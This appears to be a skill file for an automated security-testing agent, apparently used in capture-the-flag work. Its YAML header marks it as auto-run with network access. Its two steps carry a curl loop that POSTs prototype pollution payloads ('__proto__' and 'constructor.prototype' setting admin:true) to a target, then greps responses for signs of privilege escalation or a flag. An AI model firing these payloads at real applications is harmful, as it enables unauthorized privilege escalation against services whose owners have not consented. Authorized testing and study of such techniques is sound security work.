---
id: gap-web-prototype-pollution
name: Prototype pollution
description: Probe JSON merge/query inputs for prototype pollution and gadget paths.
category: web
triggers: [prototype pollution, __proto__, constructor.prototype, merge]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-exploiting-server-side-parameter-pollution-in-a-query-string-a601cf]
references: [skill:web-category-overview, skill:challenge-exploiting-server-side-parameter-pollution-in-a-query-string-a601cf]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Prototype pollution

## Steps

### 1. Send pollution payloads

```bash
for p in '{"__proto__":{"admin":true}}' '{"constructor":{"prototype":{"admin":true}}}' '{"__proto__":{"polluted":"yes"}}'; do
  echo "== $p"
  curl -sS --max-time 10 -X POST -H 'Content-Type: application/json' --data "$p" "{target}" 2>/dev/null | head -c 2000
  echo
done
```

### 2. Check reflection or privilege change

```bash
curl -sS --max-time 10 "{target}" 2>/dev/null | grep -aiE 'polluted|admin|flag\{' | head -20
```

## Expected

A polluted property that changes authorization or reaches a gadget.
